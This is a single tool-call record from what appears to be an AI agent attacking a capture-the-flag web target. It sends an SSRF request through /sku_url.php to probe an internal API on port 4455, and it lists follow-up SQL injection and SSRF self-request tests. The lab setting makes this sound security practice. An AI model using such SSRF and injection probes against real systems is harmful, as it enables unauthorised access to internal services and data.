# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, probe internal SKU model API on port 4455 via SSRF","directly_call_identifier":"ssrf_internal_api_4455","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"url=http://127.0.0.1:4455/","redirect-times":3,"show-request":"yes","timeout":15,"url":"http://127.0.0.1:8081/sku_url.php"},"next_movements":[{"content":"通过SSRF探测内部API 127.0.0.1:4455，绕过端口限制获取flag","id":"ssrf_port_4455_probe","op":"add"},{"content":"对/sku_add.php的sku/name/description参数进行SQL注入测试","id":"sku_add_sqli_test","op":"add"},{"content":"测试url=http://127.0.0.1:8081/检查SSRF自请求","id":"ssrf_self_request","op":"add"}]}
```

